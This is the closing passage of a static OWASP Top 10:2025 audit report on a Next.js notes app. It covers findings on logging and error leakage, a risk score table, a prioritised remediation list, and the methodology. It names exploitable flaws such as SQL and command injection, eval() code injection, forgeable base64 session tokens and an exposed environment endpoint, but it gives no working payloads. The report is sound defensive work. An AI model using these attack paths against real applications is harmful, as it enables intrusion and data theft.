- **Recommendation:** Use a structured logging library like `pino` or `winston` with file/service output, log levels, and structured JSON format.

#### MEDIUM — No Security Event Audit Logging
- **File:** Multiple
- **Line(s):** N/A
- **CWE:** CWE-223: Omission of Security-relevant Information
- **Description:** Critical security events are not logged: failed authentication attempts (only username/password logged, not the failure reason), access control failures, admin actions, password resets, account creation/deletion, and permission changes have no audit trail.
- **Evidence:** No logging on authorization failures in `notes/[id]/route.ts`, `admin/users/route.ts`, or `reset/route.ts`.
- **Recommendation:** Add structured audit logging for all security-relevant events:
  ```typescript
  logEvent('auth_failure', { username, reason: 'invalid_password', ip: req.ip });
  logEvent('access_denied', { userId, resource: 'admin/users', ip: req.ip });
  logEvent('password_reset', { userId, ip: req.ip });
  ```

---

### A10:2025 — Mishandling of Exceptional Conditions

#### HIGH — Internal Error Details Returned to Clients
- **File:** `src/app/api/auth/register/route.ts`, `src/app/api/search/route.ts`, `src/app/api/export/route.ts`
- **Line(s):** `register/route.ts:24-26`, `search/route.ts:16-18`, `export/route.ts:17-18`
- **CWE:** CWE-209: Generation of Error Message Containing Sensitive Information
- **Description:** Multiple endpoints return internal error details including `err.message`, `err.stack`, `err.stderr`, and raw SQL queries. This provides attackers with detailed information about the server internals, aiding in crafting targeted attacks.
- **Evidence:**
  ```typescript
  // register/route.ts
  { error: 'Registration failed', detail: err.message, stack: err.stack }

  // search/route.ts
  { error: 'Search failed', detail: err.message, sql }

  // export/route.ts
  { error: err.message, stderr: err.stderr }
  ```
- **Recommendation:** Return generic error messages to clients and log details server-side:
  ```typescript
  catch (err: any) {
    console.error('Operation failed:', err);
    return NextResponse.json({ error: 'An internal error occurred' }, { status: 500 });
  }
  ```

#### MEDIUM — No Global Error Handler
- **File:** `src/app/`
- **Line(s):** N/A (missing file)
- **CWE:** CWE-755: Improper Handling of Exceptional Conditions
- **Description:** The application has no global error boundary or error handling page. Unhandled exceptions in server components will expose Next.js default error pages which may leak internal details in development mode.
- **Evidence:** No `error.tsx`, `global-error.tsx`, or `not-found.tsx` files exist in the app directory.
- **Recommendation:** Create `src/app/error.tsx` and `src/app/global-error.tsx`:
  ```tsx
  'use client';
  export default function Error({ error, reset }: { error: Error; reset: () => void }) {
    return (
      <div>
        <h2>Something went wrong</h2>
        <button onClick={reset}>Try again</button>
      </div>
    );
  }
  ```

---

## Risk Score Breakdown

Scoring: Critical = 10 pts, High = 7 pts, Medium = 4 pts, Low = 2 pts, Info = 0 pts.

| Category | Critical | High | Medium | Low | Info | Points |
|----------|----------|------|--------|-----|------|--------|
| A01 — Broken Access Control        | 3 | 2 | 0 | 0 | 0 | 44 |
| A02 — Security Misconfiguration    | 0 | 2 | 2 | 0 | 0 | 22 |
| A03 — Supply Chain Failures        | 0 | 3 | 1 | 0 | 0 | 25 |
| A04 — Cryptographic Failures       | 2 | 2 | 0 | 0 | 0 | 34 |
| A05 — Injection                    | 2 | 1 | 0 | 0 | 0 | 27 |
| A06 — Insecure Design              | 0 | 0 | 3 | 1 | 0 | 14 |
| A07 — Authentication Failures      | 0 | 3 | 2 | 0 | 0 | 29 |
| A08 — Data Integrity Failures      | 1 | 0 | 1 | 0 | 0 | 14 |
| A09 — Logging & Alerting Failures  | 1 | 1 | 2 | 0 | 0 | 25 |
| A10 — Exceptional Conditions       | 0 | 1 | 1 | 0 | 0 | 11 |
| **Total**                           | **9** | **15** | **12** | **1** | **0** | **245** |

**Risk Rating:** 245 — **Critical Risk** (61+ = Critical)

---

## Remediation Priority

Address these items in this order — each one represents an actively exploitable remote vulnerability:

1. **SQL Injection in `/api/search`** — Unauthenticated full database extraction. Switch to parameterized query immediately. (5 min fix)

2. **OS Command Injection in `/api/export`** — Unauthenticated remote code execution. Replace `exec()` with `execFile()`, add auth, and validate filenames. (15 min fix)

3. **Code Injection via `eval()` in `/api/import`** — Authenticated remote code execution. Remove `eval()` entirely and use predefined filters. (10 min fix)

4. **Debug endpoint exposes `process.env`** — Unauthenticated access to all secrets. Delete `/api/debug/route.ts` immediately. (1 min fix)

5. **Forgeable session tokens** — Any attacker can impersonate any user by base64-encoding a user ID. Implement HMAC-signed or server-side sessions. (30 min fix)

6. **MD5 password hashing** — All passwords crackable in seconds with rainbow tables. Migrate to bcrypt/argon2. Requires re-hashing all passwords. (1-2 hr fix including migration)

7. **Admin endpoint missing role check** — Any authenticated user can dump all users' password hashes. Add admin role verification and remove password_hash from response. (5 min fix)

8. **IDOR on notes endpoints** — Any authenticated user can read/edit/delete any note. Add ownership checks. (15 min fix)

9. **Stored XSS via dangerouslySetInnerHTML** — Attackers can inject JavaScript into note bodies. Add DOMPurify sanitization. (10 min fix)

10. **Plaintext passwords in logs** — Remove password from login log event immediately. (1 min fix)

11. **SSRF in preview endpoint** — Add URL allowlist and block internal network ranges. (15 min fix)

12. **Vulnerable dependencies** — Update lodash, axios, and jsonwebtoken to patched versions. (5 min fix)

13. **Session cookie security flags** — Set httpOnly, secure, sameSite on all session cookies. (5 min fix)

14. **Reset token returned in response / weak generation** — Use crypto.randomBytes, send via email only, add expiration. (30 min fix)

15. **User enumeration** — Unify error messages on login and reset endpoints. (5 min fix)

---

## Methodology

This audit was performed using static analysis against the OWASP Top 10:2025 framework. Each category was evaluated using pattern-matching (grep), code review (file reading), dependency analysis, and configuration inspection. The analysis covered source code, configuration files, dependency manifests, and environment settings.

**Limitations:** This is a static analysis — it does not include dynamic/runtime testing, penetration testing, or network-level analysis. Some vulnerabilities may only be discoverable through dynamic testing.

## References

- [OWASP Top 10:2025](https://owasp.org/Top10/2025/)
- [OWASP Application Security Verification Standard](https://owasp.org/www-project-application-security-verification-standard/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
